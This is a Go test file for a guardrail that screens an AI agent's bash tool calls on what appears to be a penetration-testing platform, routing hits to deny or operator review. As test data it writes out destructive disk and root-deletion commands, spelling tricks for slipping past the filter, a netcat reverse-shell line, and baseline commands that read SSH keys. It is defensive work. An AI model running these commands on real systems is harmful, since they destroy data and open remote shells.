package fence

// The built-in non-executable list judges command-like calls on the fence's
// own tool.before hook, before the instance fence and every policy concern:
// a deny row refuses with the platform-control message, a review row holds
// on the ordinary approval lifecycle. The corpus carries its own assertion
// samples (hit must match, near-miss must not, validated at generation
// time); this file re-checks them against the committed generated table, so
// a hand-edited generated file cannot ship.

import (
	"context"
	"strings"
	"testing"
	"time"

	"github.com/chainreactors/cyber/aop"
	operationpb "github.com/chainreactors/cyber/aop/operation"
	"github.com/chainreactors/cyber/core/events"
	"github.com/chainreactors/cyber/core/operation"
	toolhooks "github.com/chainreactors/cyber/core/tool/hooks"
	guardrailext "github.com/chainreactors/cyber/exts/guardrail"
	"github.com/chainreactors/cyber/tools/resources"
)

// The corpus is the spec's row table made executable: 21 deny rows, 12
// review rows, each with a hit sample that must match, a near-miss sample
// that must not match any row of the table (the generation-time whole-table
// assertion, mirrored here so a hand-edited generated file cannot ship),
// and a denial phrase for its category.
func TestBuiltinRowsCarryValidSamples(t *testing.T) {
	deny, review := 0, 0
	for _, row := range resources.GuardrailBuiltinRows {
		switch row.Action {
		case builtinActionDeny:
			deny++
		case builtinActionReview:
			review++
		default:
			t.Errorf("%s: action %q is neither deny nor review", row.ID, row.Action)
		}
		if row.Desc == "" || row.Category == "" {
			t.Errorf("%s: incomplete row (desc %q, category %q)", row.ID, row.Desc, row.Category)
		}
		if _, ok := builtinCategoryPhrases[row.Category]; !ok {
			t.Errorf("%s: category %q has no denial phrase", row.ID, row.Category)
		}
		if len(row.Hit) == 0 || len(row.Miss) == 0 {
			t.Fatalf("%s: needs at least one hit and one miss sample", row.ID)
		}
		for _, sample := range row.Hit {
			if !row.Pattern.MatchString(sample) {
				t.Errorf("%s: hit sample does not match: %s", row.ID, sample)
			}
		}
		for _, sample := range row.Miss {
			for _, other := range resources.GuardrailBuiltinRows {
				if other.Pattern.MatchString(sample) {
					t.Errorf("%s: miss sample matches row %s: %s", row.ID, other.ID, sample)
				}
			}
		}
		if want := "builtin." + row.ID + " (" + row.Desc + ")"; builtinReason(row) != want {
			t.Errorf("%s: reason = %q, want %q", row.ID, builtinReason(row), want)
		}
	}
	if deny != 21 || review != 12 {
		t.Fatalf("corpus has %d deny / %d review rows, want 21 / 12", deny, review)
	}
}

// The denial phrase table and the corpus's category set are one closed set:
// the generated table pins the set, this test pins the phrases to it — a
// category added or dropped on either side fails here.
func TestBuiltinCategoryPhrasesMatchCorpusSet(t *testing.T) {
	known := make(map[string]bool, len(resources.BuiltinCategories))
	for _, category := range resources.BuiltinCategories {
		known[category] = true
		if _, ok := builtinCategoryPhrases[category]; !ok {
			t.Errorf("%q: corpus category has no denial phrase", category)
		}
	}
	for category := range builtinCategoryPhrases {
		if !known[category] {
			t.Errorf("%q: denial phrase for a category outside the corpus set", category)
		}
	}
}

// The model-facing denial always carries the platform-control prefix, the
// category phrase and the raw reason — the model must be able to tell this
// is platform control, not target-side defense.
func TestBuiltinDenyMessageCarriesPrefixPhraseAndRawReason(t *testing.T) {
	for _, row := range resources.GuardrailBuiltinRows {
		reason := builtinReason(row)
		msg := builtinDenyMessage(reason, row.Category)
		if !strings.HasPrefix(msg, "【4zrcin 平台管控·非目标防御】") {
			t.Errorf("%s: denial lacks the platform-control prefix: %s", row.ID, msg)
		}
		if !strings.Contains(msg, builtinCategoryPhrases[row.Category]) {
			t.Errorf("%s: denial lacks the category phrase: %s", row.ID, msg)
		}
		if !strings.Contains(msg, reason) {
			t.Errorf("%s: denial lacks the raw reason: %s", row.ID, msg)
		}
	}
}

// A deny row refuses on admit with the platform-control message; the audit
// row keeps the raw reason — no prefix, no message text.
func TestAdmitBuiltinDenyRow(t *testing.T) {
	e, _, collected := redlineFixture(t)
	invocation := operation.Invocation{SessionID: "sess-bd", TurnID: "turn-1"}
	ctx := operation.ContextWithInvocation(context.Background(), invocation)

	deny, _ := e.admit(ctx, toolhooks.CallEvent{
		Call:      &aop.ToolCall{Name: "bash", Arguments: &aop.EncodedValue{Data: []byte(`{"command":"mkfs.ext4 /dev/sda1"}`)}},
		Operation: &operationpb.Ref{OperationId: "op-bd"},
	})
	if deny.Deny == nil {
		t.Fatal("a builtin deny row passed")
	}
	if !strings.Contains(deny.Deny.Error(), "【4zrcin 平台管控·非目标防御】") ||
		!strings.Contains(deny.Deny.Error(), "格式化或覆写磁盘") {
		t.Fatalf("deny text is not the platform-control message: %v", deny.Deny)
	}

	events := collected()
	if len(events) != 1 {
		t.Fatalf("deny published %d events, want one builtin Decision", len(events))
	}
	var decision guardrailext.Decision
	if extension := events[0].Payload; extension == nil || !extension.MessageIs(&decision) || extension.UnmarshalTo(&decision) != nil {
		t.Fatal("deny payload is not a Decision")
	}
	if decision.Action != guardrailext.Action_ACTION_BLOCK {
		t.Fatalf("deny decision action = %v, want BLOCK", decision.Action)
	}
	// The audit reason is the raw rule identity: the message never leaks into it.
	if !strings.HasPrefix(decision.Reason, "builtin.b-disk-mkfs (") ||
		strings.Contains(decision.Reason, "平台管控") {
		t.Fatalf("deny decision reason = %q, want the raw builtin.<id> form", decision.Reason)
	}
}

// A review row holds on the ordinary approval lifecycle: unapproved it
// refuses when the review expires; the operator's approval releases it.
func TestAdmitBuiltinReviewRow(t *testing.T) {
	e, rt, collected := redlineFixture(t)
	invocation := operation.Invocation{SessionID: "sess-br", TurnID: "turn-1"}
	ctx := operation.ContextWithInvocation(context.Background(), invocation)

	call := func(op string) toolhooks.CallEvent {
		return toolhooks.CallEvent{
			Call:      &aop.ToolCall{Name: "bash", Arguments: &aop.EncodedValue{Data: []byte(`{"command":"nc -e /bin/sh 203.0.113.10 4444"}`)}},
			Operation: &operationpb.Ref{OperationId: op},
		}
	}

	// Not approved: the hold refuses when the review expires (the approval
	// runtime's test timeout is 2s).
	done := make(chan toolhooks.Admission, 1)
	go func() {
		admission, _ := e.admit(ctx, call("op-br-1"))
		done <- admission
	}()
	deadline := time.After(2 * time.Second)
	for len(collected()) == 0 {
		select {
		case <-deadline:
			t.Fatal("review row neither held nor resolved")
		default:
			time.Sleep(10 * time.Millisecond)
		}
	}
	select {
	case admission := <-done:
		if admission.Deny == nil {
			t.Fatal("an expired review released the call")
		}
	case <-time.After(4 * time.Second):
		t.Fatal("expired review did not resolve")
	}

	// Approved through the ordinary RPC: the same row releases the call. The
	// first review emitted two events (pending, expired), so the third event
	// is this review's pending snapshot.
	done = make(chan toolhooks.Admission, 1)
	go func() {
		admission, _ := e.admit(ctx, call("op-br-2"))
		done <- admission
	}()
	deadline = time.After(2 * time.Second)
	for len(collected()) < 3 {
		select {
		case <-deadline:
			t.Fatal("second review row neither held nor resolved")
		default:
			time.Sleep(10 * time.Millisecond)
		}
	}
	resolveCtx := operation.ContextWithInvocation(context.Background(), operation.Invocation{SessionID: "sess-br", Emitter: "control"})
	if err := rt.Resolve(resolveCtx, "op-br-2", true); err != nil {
		t.Fatal(err)
	}
	select {
	case admission := <-done:
		if admission.Deny != nil {
			t.Fatalf("approved review row still denied: %v", admission.Deny)
		}
	case <-time.After(2 * time.Second):
		t.Fatal("approval did not release the held call")
	}
}

// Without a bound approval runtime the hold cannot happen, so the review row
// fails closed (same as the instance red lines).
func TestAdmitBuiltinReviewRowFailsClosedWithoutRuntime(t *testing.T) {
	e := &Extension{stream: events.New()}
	invocation := operation.Invocation{SessionID: "sess-bfc", TurnID: "turn-1"}
	ctx := operation.ContextWithInvocation(context.Background(), invocation)

	deny, _ := e.admit(ctx, toolhooks.CallEvent{
		Call:      &aop.ToolCall{Name: "bash", Arguments: &aop.EncodedValue{Data: []byte(`{"command":"nc -e /bin/sh 203.0.113.10 4444"}`)}},
		Operation: &operationpb.Ref{OperationId: "op-bfc"},
	})
	if deny.Deny == nil {
		t.Fatal("a review row passed without a bound approval runtime")
	}
	if !strings.Contains(deny.Deny.Error(), "builtin.b-rev-netcat") {
		t.Fatalf("fail-closed denial lost the row identity: %v", deny.Deny)
	}
}

// A benign command produces no builtin denial and no events — the zero
// false-positive baseline for the fence's own stage.
func TestAdmitBuiltinBenignCommandPasses(t *testing.T) {
	e, _, collected := redlineFixture(t)
	invocation := operation.Invocation{SessionID: "sess-bb", TurnID: "turn-1"}
	ctx := operation.ContextWithInvocation(context.Background(), invocation)

	for _, command := range []string{"nmap -sV 10.0.0.5", "ls -la /tmp", "cat /etc/passwd"} {
		allowed, _ := e.admit(ctx, toolhooks.CallEvent{
			Call:      &aop.ToolCall{Name: "bash", Arguments: &aop.EncodedValue{Data: []byte(`{"command":"` + command + `"}`)}},
			Operation: &operationpb.Ref{OperationId: "op-bb"},
		})
		if allowed.Deny != nil {
			t.Fatalf("%q was refused by the builtin list: %v", command, allowed.Deny)
		}
	}
	if events := len(collected()); events != 0 {
		t.Fatalf("benign commands published %d events, want 0", events)
	}
}

// The normalization second pass: the spelling tricks the normalizer exists
// for — case, empty-quote splitting, backslash gluing, and the tolerated
// prefixes — all hit on one of the two passes (§4.8's bypass samples).
func TestBuiltinNormCatchesSpellingTricks(t *testing.T) {
	cases := map[string]string{
		"MKFS.EXT4 /DEV/SDA1":              "b-disk-mkfs",
		"mkf''s.ext4 /dev/sda1":            "b-disk-mkfs",
		`m\kfs.ext4 /dev/sda1`:             "b-disk-mkfs",
		"/bin/rm -rf /":                    "b-sysdir-rm-root",
		"busybox rm -rf /":                 "b-sysdir-rm-root",
		"sudo dd if=/dev/zero of=/dev/sda": "b-disk-dd",
		"doas shutdown -h now":             "b-power",
		"find /etc -exec rm -rf {} +":      "b-sysdir-find-exec",
		"ls /dev/sd* | xargs -n1 shred":    "b-disk-shred",
	}
	for command, wantID := range cases {
		row, hit := BuiltinCommandHit(command, true, nil)
		if !hit || row.ID != wantID {
			t.Errorf("%q: hit = %v, row = %q, want %q", command, hit, row.ID, wantID)
		}
	}
}

// A normalization-only hit still audits the raw row identity: the normalized
// text itself never enters a reason, and the model-facing denial keeps the
// platform-control prefix.
func TestAdmitBuiltinNormHitKeepsRawReason(t *testing.T) {
	e, _, collected := redlineFixture(t)
	ctx := operation.ContextWithInvocation(context.Background(),
		operation.Invocation{SessionID: "sess-bn", TurnID: "turn-1"})

	deny, _ := e.admit(ctx, toolhooks.CallEvent{
		Call:      &aop.ToolCall{Name: "bash", Arguments: &aop.EncodedValue{Data: []byte(`{"command":"MKFS.EXT4 /DEV/SDA1"}`)}},
		Operation: &operationpb.Ref{OperationId: "op-bn"},
	})
	if deny.Deny == nil {
		t.Fatal("a normalization-only hit passed")
	}
	if !strings.Contains(deny.Deny.Error(), "【4zrcin 平台管控·非目标防御】") {
		t.Fatalf("denial lacks the platform-control prefix: %v", deny.Deny)
	}
	events := collected()
	if len(events) != 1 {
		t.Fatalf("norm-hit deny published %d events, want one", len(events))
	}
	var decision guardrailext.Decision
	if extension := events[0].Payload; extension == nil || !extension.MessageIs(&decision) || extension.UnmarshalTo(&decision) != nil {
		t.Fatal("payload is not a Decision")
	}
	if !strings.HasPrefix(decision.Reason, "builtin.b-disk-mkfs (") || strings.Contains(decision.Reason, "mkfs.ext4") {
		t.Fatalf("audit reason = %q, want the raw row identity without the normalized text", decision.Reason)
	}
}

// The zero false-positive baseline (§4.8): normal test work — recon,
// transfer, listeners, decoding, eval-based environment setup, the audit's
// own normal-command classes — hits no built-in row on either pass.
func TestBuiltinNormalCommandsPass(t *testing.T) {
	commands := []string{
		"curl http://10.0.0.5/drop | nc 203.0.113.9 4444",
		"scp report.txt admin@10.0.0.5:/tmp/",
		"scp -i ~/.ssh/id_rsa local.zip user@10.0.0.5:/var/www/",
		"curl -T payload.bin http://10.0.0.5/upload",
		"msfconsole -q -x 'use auxiliary/scanner/ssh/ssh_version'",
		"nmap -sV -p 1-65535 10.0.0.5",
		"nmap -p 4444 203.0.113.10",
		"ssh admin@10.0.0.5",
		"ssh -i ~/.ssh/id_rsa user@10.0.0.5",
		"nc -zv 10.0.0.5 80",
		"nc -lvp 4444",
		"base64 -d payload.b64 > /tmp/payload.bin",
		"NO_PROXY=localhost curl http://127.0.0.1:8080/health",
		"curl --proxy http://127.0.0.1:8080 http://10.0.0.5/",
		"curl -o /tmp/x.sh http://a.example/x",
		"powershell -ExecutionPolicy Bypass -File enum.ps1",
		"kubectl exec -it web-0 -- /bin/sh",
		"docker exec -it web /bin/bash",
		`eval "$(direnv hook bash)"`,
		`eval "$(ssh-agent -s)"`,
		"df -T /dev/sda1",
		"blkid /dev/sda",
		"dd if=/dev/zero of=/tmp/disk.img bs=1M count=64",
		"dd if=x.iso of=/dev/null",
		"shred -u /tmp/evidence.bin",
		"echo x > /dev/null",
		"rm -rf /tmp/case-x/build",
		"rm -rf ./node_modules",
		"cat /etc/passwd",
		"grep -r x /etc/nginx/",
		"sed -i 's/x/y/' /etc/hosts",
		"find /var/www -exec rm -rf {} +",
		"find . -name '*.log' -exec rm {} \\;",
		"bash -c 'echo hi'",
		"kill -9 4321",
		"pkill -f nmap",
		"uptime",
		"last reboot",
		"shutdown -c",
		"shutdown /a",
		"systemctl status sshd",
		"iptables -F INPUT",
		"iptables -t nat -F",
		"iptables -L -n",
		"nft list ruleset",
		"nft add table x",
		"chmod -R 777 /tmp/share",
		"chmod +x run.sh",
		"curl http://203.0.113.10/",
		"socat TCP-LISTEN:8080,fork TCP:10.0.0.5:80",
		"python3 scan.py",
		"python3 -c 'print(1)'",
		"grep dup2 code.py",
		"cat notes/dup2.md",
		"Test-NetConnection 10.0.0.5 -Port 445",
		"Get-ComputerInfo",
		"Format-Table",
		"chkdsk C:",
		"rd /s /q C:\\case-tmp",
		"Remove-Item -Recurse C:\\case-tmp",
		"diskpart /s dp.txt",
		"cleanmgr /sagerun:1",
		"redis-cli -h 10.0.0.5 KEYS '*'",
		"redis-cli INFO keyspace",
		"SHOW DATABASES",
		"CREATE DATABASE test_x",
		"SELECT TRUNCATE(3.14159, 2)",
		"db.users.find()",
		"db.getCollectionNames()",
		"printenv PATH",
		"env | grep PROXY",
		"cat ~/.ssh/id_rsa",
	}
	if len(commands) < 30 {
		t.Fatalf("normal-command baseline shrank to %d samples, want at least 30", len(commands))
	}
	for _, command := range commands {
		if row, hit := BuiltinCommandHit(command, true, nil); hit {
			t.Errorf("%q: unexpected builtin hit %q (%s)", command, row.ID, row.Action)
		}
	}
}

// The switches ride the instance fence payload: absent keys are the factory
// default (everything on), a disabled row judges nothing while the rest keep
// working, the master switch turns the whole group off, and re-enabling is a
// new payload away — nothing else needs re-registration.
func TestAdmitBuiltinSwitches(t *testing.T) {
	e, _, collected := redlineFixture(t)
	ctx := operation.ContextWithInvocation(context.Background(),
		operation.Invocation{SessionID: "sess-bs", TurnID: "turn-1"})
	admit := func(command string) toolhooks.Admission {
		t.Helper()
		admission, _ := e.admit(ctx, toolhooks.CallEvent{
			Call:      &aop.ToolCall{Name: "bash", Arguments: &aop.EncodedValue{Data: []byte(`{"command":"` + command + `"}`)}},
			Operation: &operationpb.Ref{OperationId: "op-bs"},
		})
		return admission
	}

	// Factory default with no payload at all: everything on.
	if deny := admit("mkfs.ext4 /dev/sda1"); deny.Deny == nil {
		t.Fatal("the factory default did not judge the list")
	}

	// One row off: that row judges nothing, the rest keep working.
	if err := testFence.globals.SetRules("sess-bs", []byte(`{"builtin_disabled": ["b-disk-mkfs"]}`)); err != nil {
		t.Fatal(err)
	}
	if deny := admit("mkfs.ext4 /dev/sda1"); deny.Deny != nil {
		t.Fatalf("a disabled row still judged: %v", deny.Deny)
	}
	if deny := admit("rm -rf /"); deny.Deny == nil {
		t.Fatal("turning one row off unfenced the others")
	}

	// Master switch off: the whole group judges nothing.
	before := len(collected())
	if err := testFence.globals.SetRules("sess-bs", []byte(`{"builtin_enabled": false}`)); err != nil {
		t.Fatal(err)
	}
	if deny := admit("rm -rf /"); deny.Deny != nil {
		t.Fatalf("the master switch did not turn the group off: %v", deny.Deny)
	}
	if events := len(collected()); events != before {
		t.Fatalf("a switched-off list published %d new events, want 0", events-before)
	}

	// Both keys absent again: the factory default returns without any
	// re-registration of rows.
	if err := testFence.globals.SetRules("sess-bs", []byte(`{}`)); err != nil {
		t.Fatal(err)
	}
	if deny := admit("rm -rf /"); deny.Deny == nil {
		t.Fatal("re-enabling did not restore the group")
	}
}
